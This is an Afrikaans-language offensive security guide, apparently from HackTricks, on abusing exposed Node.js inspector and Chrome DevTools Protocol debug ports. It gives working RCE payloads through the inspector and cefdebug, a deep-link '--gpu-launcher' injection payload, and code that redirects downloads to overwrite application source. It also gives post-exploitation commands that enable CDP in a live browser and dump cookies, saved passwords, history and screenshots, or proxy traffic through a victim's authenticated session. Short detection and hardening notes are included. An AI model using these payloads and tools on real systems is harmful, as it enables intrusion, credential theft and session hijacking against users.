# <span class="translation-source-anchor" id="node-inspectorcef-debug-abuse"></span>Misbruik van Node-inspekteur/CEF-ontfouting

{{#include ../../banners/hacktricks-training.md}}

Historiese praktiese voorbeelde sluit die Multimaster-deurloop en die CVE-2019-1414-aanval op die Visual Studio Code-ontfouter in; gebruik dit as weergawe-spesifieke konteks, eerder as om aan te neem dat elke huidige Electron- of Chromium-teiken dieselfde primitiewe blootstel.<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

[Uit die dokumentasie](https://nodejs.org/learn/getting-started/debugging): Wanneer ’n Node.js-proses met die `--inspect`-skakelaar begin word, luister dit vir ’n ontfoutingskliënt. **By verstek** luister dit op gasheer en poort **`127.0.0.1:9229`**. Elke proses kry ook ’n **unieke** **UUID** toegeken.<sup>[[4]](#references)</sup>

Ontfoutingskliënte moet die gasheeradres, poort en UUID ken en spesifiseer om te koppel. ’n Volledige URL sal ongeveer soos `ws://127.0.0.1:9229/0f2c936f-b1cd-4ac9-aab3-f63b0f33d55e` lyk.<sup>[[4]](#references)</sup>

> [!WARNING]
> Aangesien die **ontfouter volle toegang tot die Node.js-uitvoeringsomgewing het**, kan ’n kwaadwillige akteur wat aan hierdie poort kan koppel, moontlik arbitrêre kode namens die Node.js-proses uitvoer (**moontlike voorregte-eskalasie**).<sup>[[4]](#references)</sup>

Daar is verskeie maniere om ’n inspekteur te begin:<sup>[[4]](#references)</sup>

```bash
node --inspect app.js #Will run the inspector in port 9229
node --inspect=4444 app.js #Will run the inspector in port 4444
node --inspect=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
node --inspect-brk=0.0.0.0:4444 app.js #Will run the inspector all ifaces and port 4444
# --inspect-brk also pauses at the start of the user script

node --inspect --inspect-port=0 app.js #Will run the inspector in a random port
# Note that using "--inspect-port" without "--inspect" or "--inspect-brk" won't run the inspector
```

Wanneer jy ’n proses met inspeksie begin, sal iets soos die volgende verskyn:<sup>[[4]](#references)</sup>

```
Debugger ending on ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
For help, see: https://nodejs.org/en/docs/inspector
```

Prosesse gebaseer op **CEF** (**Chromium Embedded Framework**) kan ’n ontfouter blootstel met `--remote-debugging-port=9222`. Dit stel die blaaier bloot deur die [**Chrome DevTools-protokol**](https://chromedevtools.github.io/devtools-protocol/), eerder as ’n Node.js-inspekteur; Node.js-`process`-gebaseerde loonvragte is dus nie by verstek direk toepaslik nie.<sup>[[2]](#references)[[5]](#references)</sup>

Wanneer jy ’n ontfoute blaaier begin, sal iets soos die volgende verskyn:<sup>[[2]](#references)[[5]](#references)</sup>

```
DevTools listening on ws://127.0.0.1:9222/devtools/browser/7d7aa9d9-7c61-4114-b4c6-fcf5c35b4369
```

### <span class="translation-source-anchor" id="enumerating-and-driving-a-cdp-endpoint"></span>Enumerering en beheer van ’n CDP-eindpunt

Die HTTP-ontdekkings-eindpunte onderskei die WebSocket van die **blaaier** van die WebSockets van individuele **teikens** (oortjie, werker, uitbreiding, ens.). Doen navraag by `/json/version` vir die blaaier-eindpunt en by `/json/list` vir teikens; die teruggestuurde `webSocketDebuggerUrl`-waardes kan dan direk met CDP se JSON-RPC-agtige boodskappe beheer word.<sup>[[5]](#references)</sup>

```bash
# Browser metadata and browser-level WebSocket
curl -s http://127.0.0.1:9222/json/version | jq

# Pages/workers and their target-level WebSockets
curl -s http://127.0.0.1:9222/json/list |
  jq '.[] | {id, type, title, url, webSocketDebuggerUrl}'

BROWSER_WS=$(curl -s http://127.0.0.1:9222/json/version | jq -r .webSocketDebuggerUrl)
PAGE_WS=$(curl -s http://127.0.0.1:9222/json/list | jq -r '[.[] | select(.type=="page")][0].webSocketDebuggerUrl')
```

Koppel byvoorbeeld met `websocat "$BROWSER_WS"` en stuur `{"id":1,"method":"Target.getTargets"}` of `{"id":2,"method":"Storage.getCookies"}`. Op ’n bladsyteiken (`websocat "$PAGE_WS"`) word `Runtime.evaluate` in daardie weergaweproses uitgevoer, en `Page.captureScreenshot` gee ’n basis64-gekodeerde skermskoot terug. `document.cookie` kan nie `HttpOnly`-koekies openbaar nie, terwyl `Storage.getCookies` die blaaier se koekiewinkel navraag.<sup>[[5]](#references)</sup>

```json
{"id":3,"method":"Runtime.evaluate","params":{"expression":"({url:location.href,title:document.title,cookie:document.cookie})","returnByValue":true}}
{"id":4,"method":"Page.captureScreenshot","params":{"format":"png"}}
```

### Blaaiers, WebSockets en dieselfde-oorsprongbeleid <a href="#browsers-websockets-and-same-origin-policy" id="browsers-websockets-and-same-origin-policy"></a>

Webwerwe wat in ’n webblaaier oop is, kan volgens die blaaier se sekuriteitsmodel WebSocket- en HTTP-versoeke maak. ’n **Aanvanklike HTTP-verbinding** is nodig om ’n **unieke ontfoutingsessie-ID te verkry**. Die **dieselfde-oorsprongbeleid** **verhoed** dat webwerwe **hierdie HTTP-verbinding** kan maak. Vir bykomende sekuriteit teen [**DNS-herbindingsaanvalle**](https://en.wikipedia.org/wiki/DNS_rebinding)**,** verifieer Node.js dat die **'Host'-opskrifte** vir die verbinding óf ’n **IP-adres** spesifiseer óf presies **`localhost`** .<sup>[[4]](#references)</sup>

> [!TIP]
> Hierdie **sekuriteitsmaatreëls verhoed dat die inspekteur uitgebuit word** om kode uit te voer deur **bloot ’n HTTP-versoek te stuur** (wat gedoen kan word deur ’n SSRF-kwesbaarheid uit te buit).<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="starting-inspector-in-running-processes"></span>Inspekteur in lopende prosesse begin

Jy kan die **sein SIGUSR1** na ’n lopende Node.js-proses stuur om dit die **inspekteur te laat begin** op die verstekpoort. Let egter daarop dat jy voldoende regte moet hê. Dit kan jou dus **bevoorregte toegang tot inligting binne die proses** gee, maar nie ’n direkte verhoging van regte nie.<sup>[[4]](#references)</sup>

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```

> [!TIP]
> Dit is nuttig in houers omdat **die proses af te sluit en ’n nuwe een te begin** met `--inspect` **nie ’n opsie is nie** , aangesien die **houer** **saam met die proses beëindig sal word** .<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="connect-to-inspectordebugger"></span>Koppel aan die inspekteur/ontfouter

Om aan ’n **Chromium-gebaseerde blaaier** te koppel, kan die URL’s `chrome://inspect` of `edge://inspect` onderskeidelik vir Chrome of Edge besoek word. Deur op die Configure-knoppie te klik, moet jy seker maak dat die **teikengasheer en -poort** korrek gelys is. Die beeld toon ’n voorbeeld van afstandkode-uitvoering (RCE):<sup>[[2]](#references)[[4]](#references)</sup>

![Nadat ’n URL om toegang tot die ontfouter te verkry, sal verskyn. Bv. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d - Koppel aan inspekteur/ontfouter: Om aan ’n Chromium-gebaseerde blaaier te koppel, ...](<../../images/image (674).png>)

Met die **opdragreël** kan jy soos volg aan ’n ontfouter/inspekteur koppel:<sup>[[2]](#references)[[4]](#references)</sup>

```bash
node inspect <ip>:<port>
node inspect 127.0.0.1:9229
# RCE example from debug console
debug> exec("process.mainModule.require('child_process').exec('/Applications/iTerm.app/Contents/MacOS/iTerm2')")
```

Die nutsprogram [**https://github.com/taviso/cefdebug**](https://github.com/taviso/cefdebug) laat jou toe om **inspekteurs** te vind wat plaaslik loop en **kode daarin in te spuit**.<sup>[[2]](#references)</sup>

```bash
#List possible vulnerable sockets
./cefdebug.exe
#Check if possibly vulnerable
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.version"
#Exploit it
./cefdebug.exe --url ws://127.0.0.1:3585/5a9e3209-3983-41fa-b0ab-e739afc8628a --code "process.mainModule.require('child_process').exec('calc')"
```

> [!TIP]
> Let daarop dat **Node.js-RCE-uitbuitings nie sal werk nie** as jy via die [**Chrome DevTools-protokol**](https://chromedevtools.github.io/devtools-protocol/) aan ’n blaaier gekoppel is (jy moet die API nagaan om interessante dinge te vind om daarmee te doen).<sup>[[2]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="rce-in-nodejs-debuggerinspector"></span>RCE in Node.js-ontfouter/inspekteur

> [!TIP]
> As jy hier beland het omdat jy wil weet hoe om [**RCE vanaf ’n XSS in Electron te kry, kyk asseblief na hierdie bladsy.**](../../desktop-application-security/electron-desktop-apps/index.html)

Sommige algemene maniere om **RCE** te verkry wanneer jy aan ’n Node-**inspekteur** kan **koppel** , is om iets soos die volgende te gebruik (dit lyk of dit **nie sal werk met ’n verbinding via die Chrome DevTools-protokol nie**):<sup>[[2]](#references)</sup>

```javascript
process.mainModule.require("child_process").exec("calc")
window.appshell.app.openURLInDefaultBrowser("c:/windows/system32/calc.exe")
require("child_process").spawnSync("calc.exe")
Browser.open(JSON.stringify({ url: "c:\\windows\\system32\\calc.exe" }))
```

## <span class="translation-source-anchor" id="chrome-devtools-protocol-payloads"></span>Chrome DevTools-protokol-loë

Jy kan die API hier nagaan: [https://chromedevtools.github.io/devtools-protocol/](https://chromedevtools.github.io/devtools-protocol/).<sup>[[5]](#references)</sup>
In hierdie afdeling lys ek net interessante dinge wat ek gevind het wat mense gebruik het om hierdie protokol uit te buit.

### <span class="translation-source-anchor" id="chrome-136-default-profile-restriction"></span>Beperking op die verstekprofiel in Chrome 136+

Vanaf **Chrome 136** ignoreer Chrome `--remote-debugging-port` en `--remote-debugging-pipe` wanneer hulle op die **verstek Chrome-datagids** gerig is. Die skakelaar moet saam met ’n nie-standaard `--user-data-dir` gebruik word. Die afsonderlike enkripsiesleutel en geïsoleerde blaaierstatus daarvan voorkom dat die eenvoudige vlaggebaseerde tegniek die gebruiker se gewone geverifieerde profiel blootlê. Daar moet nie sonder verifikasie aanvaar word dat hierdie Chrome-spesifieke beperking ook geld vir ouer Chrome-weergawes, Chrome for Testing, Electron-/CEF-toepassings of ander Chromium-afgeleides nie.<sup>[[14]](#references)</sup>

```bash
# Valid current-Chrome debugging setup, but this is a new isolated profile
google-chrome --remote-debugging-port=9222 --user-data-dir=/tmp/chrome-cdp-lab
```

Om dus te sien dat ’n huidige Chrome-proses slegs met `--remote-debugging-port` begin is, bewys **nie** dat CDP aktief geword het nie. Bevestig die luisterpoort en `/json/version`, en bepaal watter profiel dit werklik gebruik.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="parameter-injection-via-deep-links"></span>Parameterinspuiting via diepskakels

In die [**CVE-2021-38112**](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/) het Rhino Security ontdek dat ’n toepassing gebaseer op CEF ’n pasgemaakte UR**I** in die stelsel geregistreer het (workspaces://index.html) wat die volledige URI ontvang het en daarna die CEF-gebaseerde toepassing **begin het** met ’n konfigurasie wat gedeeltelik uit daardie URI saamgestel is.<sup>[[8]](#references)</sup>

Daar is ontdek dat die URI-parameters URL-gedekodeer en gebruik is om die CEF-basistoepassing te begin, wat ’n gebruiker toegelaat het om die vlag **`--gpu-launcher`** in die **opdragreël** te **spuit** en arbitrêre dinge uit te voer.<sup>[[8]](#references)</sup>

Dus sal ’n loonvrag soos:

```
workspaces://anything%20--gpu-launcher=%22calc.exe%22@REGISTRATION_CODE
```

calc.exe uitvoer.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-files"></span>Lêers oorskryf

Verander die vouer waarin **afgelaaide lêers gestoor word** en laai ’n lêer af om gereeld gebruikte **bronkode** van die toepassing met jou **kwaadwillige kode** te **oorskryf** .<sup>[[5]](#references)[[6]](#references)</sup>

```javascript
ws = new WebSocket(url) //URL of the chrome devtools service
ws.send(
  JSON.stringify({
    id: 42069,
    method: "Browser.setDownloadBehavior",
    params: {
      behavior: "allow",
      downloadPath: "/code/",
    },
  })
)
```

### <span class="translation-source-anchor" id="webdriver-rce-and-exfiltration"></span>RCE en data-onttrekking via WebDriver

STAR Labs het gewys dat blootgestelde WebDriver-/CDP-dienste arbitrêre lêerlesings en RCE moontlik kan maak; DNS-herbinding kan die ontginningsketting in sommige konfigurasies voltooi.<sup>[[9]](#references)</sup>

ChromeDriver se WebDriver-diens is apart van Chrome DevTools/CDP. Die [`goog:chromeOptions.binary`-vermoë](https://developer.chrome.com/docs/chromedriver/capabilities) kies die blaaieruitvoerbare lêer wat vir ’n nuwe sessie begin word. As ’n onbevoorregte oproeper toegang kan kry tot ’n ChromeDriver-diens wat as wortel loop, en ’n sessie kan indien met ’n uitvoerbare lêerpad wat deur die oproeper beheer word, kan daardie begin die diens se voorreggrens oorsteek. ’n Leë `/sessions`-antwoord sê nie of nuwe sessies geskep kan word nie. Gaan die proses se eienaar, werklike bereikbaarheid van die luisterpoort, sessiemagtiging, toegang tot uitvoerbare lêers en inperking na voordat jy besluit dat die pad bruikbaar is; ’n prosesnaam of gewone poort alleen is onvoldoende. [Google se sekuriteitsriglyne](https://developer.chrome.com/docs/chromedriver/security-considerations) beveel aan dat ChromeDriver onder ’n onbevoorregte rekening loop. Passiewe opsomming behoort nie ’n WebDriver-sessie te skep nie.

Vir verdere historiese gevalle rakende blaaieroutomatisering en Chromium-sekuriteit, sien die Counter WebDriver-verslag en Project Zero-kwessies 773, 1742 en 1944.<sup>[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)</sup>

### <span class="translation-source-anchor" id="enabling-cdp-inside-a-live-chromium-process"></span>CDP binne ’n lopende Chromium-proses aktiveer

Chrome se verstekprofielbeperking blokkeer slegs die aktiveringsroete via die opdragreël. Met voldoende toegang as dieselfde gebruiker om die blaaierproses te manipuleer, roep die oorspronklike [**CDP-Enabler**](https://github.com/deathflamingo/CDP-Enabler) en die Cobalt Strike- [**CDP-Enable-BOF**](https://github.com/kingofthenops/CDP-Enable-BOF) Chromium se nie-uitgevoerde `content::DevToolsAgentHost::StartRemoteDebuggingServer` binne die reeds lopende `chrome.exe` of `msedge.exe` aan. Die eindpunt behoort dus aan die werklike profiel, met sy oortjies, uitbreidings, koekies en geverifieerde toestand.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

Vir gewone x64 Chrome-/Edge-prosesse vind die BOF die blaaiervenster en gelaaide `chrome.dll`/`msedge.dll`, skandeer die afgeleë PE vir gemaskerde handtekeninge, ken geheuestompe en ’n konteksblok toe, vervang tydelik die vensterprosedure, en stuur die finale oproep op die blaaier se **UI-draad** af. Die relevante looptydinsette is `StartRemoteDebuggingServer`, Chromium se `operator new`, `TCPServerSocketFactory::CreateForHttpServer` en die fabriek se vtable. Uitvoering stop tensy elke verpligte handtekening ’n unieke treffer oplewer.<sup>[[15]](#references)[[16]](#references)</sup>

Die BOF aanvaar ’n blaaiermodus en ’n opsionele poort. Sy hulpskrip kan dan die eindpunt verifieer en koekies versamel; `chrome-iso` is ’n aparte roete vir Chrome se Windows-prosesisolasiegrens.<sup>[[16]](#references)</sup>

```text
cdp-enable chrome
cdp-enable edge 9301
cdp-enable chrome-iso
python .\grab_cookies.py --port 9222 --output cookies.json
```

Die `chrome-iso`-roete gebruik slegs handvatsels met beperkte navraagtoegang tot die geïsoleerde proses. Dit identifiseer die geïnstalleerde `chrome.dll` waarvan die PE-beeldgrootte met dié van die lewendige proses ooreenstem, los simbole vanaf daardie plaaslike beeld op, en gebruik Chromium se `WindowImpl`-versending, tesame met sinchroniese `WM_COPYDATA` en ’n bestaande User32-haak in die beeld, om die UI-draad te bereik.<sup>[[16]](#references)</sup>

> [!WARNING]
> Dit is ’n **tegniek vir manipulasie van die blaaierproses ná kompromittering** , nie ’n netwerkomseiling sonder verifikasie nie. Dit is bouweergawe-afhanklik omdat die betrokke C++-simbole nie uitgevoer word nie en ná blaaieropdaterings kan verander.<sup>[[15]](#references)[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="refreshing-signatures-after-browser-updates"></span>Verfris handtekeninge ná blaaieropdaterings

Gebruik die presiese weergawe van `chrome.dll` of `msedge.dll` wat op die teiken geïnstalleer is, en die ooreenstemmende PDB. `symchk.exe` van die Windows SDK laai die simbole af; die bewaarplek se skrifte vind dan `StartRemoteDebuggingServer`, lei die insette vir die geheueverdeler/sokfabriek af, of bekragtig elke handtekening wat in die BOF ingebed is.<sup>[[16]](#references)[[18]](#references)</sup>

```powershell
# Run from a directory containing the exact target DLL
& 'C:\Program Files (x86)\Windows Kits\10\Debuggers\x64\symchk.exe' /v chrome.dll /s 'srv*C:\symbols*https://chromium-browser-symsrv.commondatastorage.googleapis.com'
symchk /v /ocx edge-symchk.txt /s 'SRV*C:\symbols*https://msdl.microsoft.com/download/symbols' .\msedge.dll

python .\find_start_server.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll 'C:\symbols\...\chrome.dll.pdb'
python .\find_cdp_inputs.py .\chrome.dll --validate-bof-signatures
```

’n Resultaat met geen of verskeie treffers moet nie met ’n arbitrêre adres vervang word nie. As ’n bekende `operator new`- of `CreateForHttpServer`-patroon te veel verander het om ’n nuwe masker daaruit af te lei, gebruik `pe_signature_finder.py` saam met die PDB om daardie simbool te ondersoek en ’n greepvolgorde af te lei wat uniek in die teikenmodule is.<sup>[[16]](#references)[[18]](#references)</sup>

#### <span class="translation-source-anchor" id="authenticated-browser-extraction-with-cdp-toolkit"></span>Onttrekking uit ’n geverifieerde blaaier met CDP Toolkit

Hierdie tegniek dekripteer nie App-Bound Encryption (ABE) vanlyn nie en verwyder ook nie toestelbinding nie. In plaas daarvan behandel dit die wettige blaaier as ’n **dekripsie-orakel en gevolmagtigde vir geverifieerde interaksie**: `Storage.getCookies` vra die lewendige blaaier om sy koekiestoor, terwyl navigasie-/skermuitsendingwerkstrome versoeke, berging, ondernemingsverifikasie en toestelgebonde gedrag binne die slagoffer se bestaande blaaier hou.<sup>[[17]](#references)[[18]](#references)</sup>

Nadat die terugvoerroete van die plaaslike CDP-luisteraar deur die operateur se draaipunt gestuur is, kan [**CDP Toolkit**](https://github.com/kingofthenops/CDP-toolkit) algemene artefakte opspoor en versamel.<sup>[[17]](#references)[[18]](#references)</sup>

```powershell
pip install -e .
cdptk discover --cdp-endpoint http://127.0.0.1:9222
cdptk tabs list --cdp-endpoint http://127.0.0.1:9222
cdptk cookies dump --cdp-endpoint http://127.0.0.1:9222 --out cookies.json
cdptk tabs screenshot 1 --cdp-endpoint http://127.0.0.1:9222 --out tab.png
cdptk history search azure --cdp-endpoint http://127.0.0.1:9222 --limit 50
cdptk bookmarks list --cdp-endpoint http://127.0.0.1:9222 --out bookmarks.json
cdptk saved-passwords list --cdp-endpoint http://127.0.0.1:9222
cdptk extensions list --cdp-endpoint http://127.0.0.1:9222
```

`discover`, `tabs list`, `cookies dump` en `tabs screenshot` is hoofsaaklik omhulsels om `/json/version`, die teikenlys, `Storage.getCookies` en `Page.captureScreenshot`. Geskiedenis, boekmerke, uitbreidings en wagwoordmetadata vereis eerder ’n tydelike `chrome://`/`edge://`-WebUI-teiken: die gereedskapstel wag totdat die koppelvlak weergegee is, ondersoek sy model of DOM, versamel die resultaat, en sluit die teiken.<sup>[[17]](#references)[[18]](#references)</sup>

`saved-passwords dump` gaan verder: dit maak die oorsprong van die werklike gestoorde aanmeldings oop, fokus ’n geloofsbrieffeld, kies die inheemse outovulvoorstel met CDP-invoergebeurtenisse en lees die ingevulde waardes. Die oorsprong/poort/pad moet nou ooreenstem met die gestoorde-wagwoord-gebied; sigbare modus is die betroubare verstek, omdat die voorstelopspringvenster inheemse blaaier-koppelvlak is.<sup>[[17]](#references)[[18]](#references)</sup>

Vir regstreekse interaksie stroom `browser-takeover screencast` rame en stuur invoer na ’n werklike teiken (insluitend agtergrond- of buite-skerm-modusse). `browser-takeover proxy` aanvaar daarenteen HTTP- en HTTPS-`CONNECT`-verbindings plaaslik en maak stroomop-versoeke deur verborge Chrome-teikens, met terugval na agtergrondoortjies waar verborge teikens nie beskikbaar is nie; dit behou die slagoffer se netwerk-/verifikasiekonteks, maar is minder getrou vir komplekse kliëntkanttoepassings, omdat die operateur se blaaier die teruggestuurde inhoud weergee.<sup>[[17]](#references)[[18]](#references)</sup>

Vir opsporing moet jy nie net op `--remote-debugging-*`-opdragreëltelemetrie staatmaak nie: korreleer ook ongewone handvatsels en geheuebewerkings teen blaaierprosesse (`PROCESS_VM_OPERATION`, `PROCESS_VM_WRITE`, draadskepping), DLL-inspuiting en onverwagte loopback-luistersokke wat deur Chrome/Edge besit word.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Na-uitbuiting

In ’n werklike omgewing, en **nadat ’n gebruiker se rekenaar gekompromitteer is** waarop ’n Chromium-gebaseerde blaaier gebruik word, was ’n historiese tegniek om die blaaier met ontfouting geaktiveer te herbegin en die loopback-poort aan te stuur. Dit kan die slagoffer se blaai-toestand blootstel op produkte/weergawes wat steeds die gekose profiel aanvaar, maar Chrome 136+ sal dit nie op sy verstekdatagids toepas nie.<sup>[[7]](#references)[[14]](#references)</sup>

Die oorspronklike herbeginopdrag word hieronder bewaar vir ouer-/weergawespesifieke teikens. Die tweede opdrag is die ondersteunde vorm vir die huidige Chrome, maar dit skep ’n geïsoleerde profiel in plaas daarvan om die slagoffer se normale geverifieerde toestand te heropen.<sup>[[7]](#references)[[14]](#references)</sup>

```powershell
# Historical: verify whether the target actually honors it
Start-Process "Chrome" "--remote-debugging-port=9222 --restore-last-session"

# Current Chrome: CDP works, but against a new profile
Start-Process "Chrome" "--remote-debugging-port=9222 --user-data-dir=$env:TEMP\chrome-cdp"
```

Vir Chromium-herbegin-, uitbreidings- en CDP-tegnieke wat spesifiek op macOS betrekking het, sien [macOS Chromium-inspuiting](../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md).



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [HackTheBox - Veelmeester (IppSec)](https://www.youtube.com/watch?v=iwR746pfTEc&t=6345s)
- [2] [taviso/cefdebug - CEF/Chromium-ontfouterinspeksie- en uitbuitingshulpmiddel](https://github.com/taviso/cefdebug)
- [3] [CVE-2019-1414: Afstandskode-uitvoering in Visual Studio Code via Chrome DevTools-ontfouter](https://iwantmore.pizza/posts/cve-2019-1414.html)
- [4] [Node.js-ontfoutingsgids - Aan die gang kom](https://nodejs.org/learn/getting-started/debugging)
- [5] [Chrome DevTools-protokol](https://chromedevtools.github.io/devtools-protocol/)
- [6] [corCTF 2021-verslag - saasme (Larry Yuan)](https://larry.science/post/corctf-2021/#saasme-2-solves)
- [7] [Na-uitbuiting: Misbruik van Chrome se ontfoutingsfunksie om blaaisessies op afstand waar te neem en te beheer](https://embracethered.com/blog/posts/2020/chrome-spy-remote-control/)
- [8] [CVE-2021-38112: Afstandskode-uitvoering in AWS WorkSpaces](https://rhinosecuritylabs.com/aws/cve-2021-38112-aws-workspaces-rce/)
- [9] [Praat jy met my? - WebDriver-afstandskode-uitvoering via DNS-herbinding en CDP (STAR Labs)](https://starlabs.sg/blog/2021/04-you-talking-to-me/)
- [10] [Counter Webdriver - Van bot tot afstandskode-uitvoering](https://medium.com/@knownsec404team/counter-webdriver-from-bot-to-rce-b5bfb309d148)
- [11] [Google Project Zero-kwessie 773 (Chromium-foutspoorder)](https://bugs.chromium.org/p/project-zero/issues/detail?id=773)
- [12] [Google Project Zero-kwessie 1742 (Chromium-foutspoorder)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1742)
- [13] [Google Project Zero-kwessie 1944 (Chromium-foutspoorder)](https://bugs.chromium.org/p/project-zero/issues/detail?id=1944)
- [14] [Veranderinge aan afstandontfoutingskakelaars om sekuriteit te verbeter - Chrome vir ontwikkelaars](https://developer.chrome.com/blog/remote-debugging-port)
- [15] [CDP in ’n lopende Edge-blaaier inspuit: ’n Diepduik in instrumentering van ’n blaaier tydens looptyd](https://deathflamingo.com/blog/cdp_enabler/)
- [16] [kingofthenops/CDP-Enable-BOF](https://github.com/kingofthenops/CDP-Enable-BOF)
- [17] [kingofthenops/CDP-toolkit](https://github.com/kingofthenops/CDP-toolkit)
- [18] [SpecterOps - Die terugkeer van die Koekie-monster](https://specterops.io/blog/2026/08/13/chrome-devtools-protocol-cookie-theft/)
{{#include ../../banners/hacktricks-training.md}}
